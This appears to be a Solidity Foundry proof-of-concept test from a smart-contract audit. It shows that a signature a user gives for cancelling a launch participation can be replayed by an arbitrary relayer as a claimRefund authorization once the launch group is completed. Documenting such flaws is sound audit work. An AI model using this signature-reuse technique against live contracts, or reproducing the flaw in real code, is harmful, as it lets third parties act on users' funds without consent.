// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_254_L03_r1 is ExhibitHarness {
    address internal relayer = address(0xBEEF);

    function exploit() internal override {
        _victim(user1);
        _attacker(relayer);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupActiveParticipation();

        CancelParticipationRequest memory cancelReq = _makeCancelRequest();
        bytes memory sig = _signRequest(abi.encode(cancelReq));

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        ClaimRefundRequest memory claimReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        uint256 beforeBal = currency.balanceOf(user1);
        bytes memory data = abi.encodeWithSelector(launch.claimRefund.selector, claimReq, sig);
        vm.prank(relayer);
        (bool ok,) = address(launch).call(data);
        assertTrue(ok, "relayer claimRefund failed");
        uint256 afterBal = currency.balanceOf(user1);
        assertGt(afterBal, beforeBal, "victim did not receive refund");
    }

    function _setupActiveParticipation() private {
        _setupLaunchGroup();
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _makeCancelRequest() private view returns (CancelParticipationRequest memory) {
        ParticipationRequest memory req = _createParticipationRequest();
        return CancelParticipationRequest({
            chainId: req.chainId,
            launchId: req.launchId,
            launchGroupId: req.launchGroupId,
            launchParticipationId: req.launchParticipationId,
            userId: req.userId,
            userAddress: req.userAddress,
            requestExpiresAt: req.requestExpiresAt
        });
    }
}
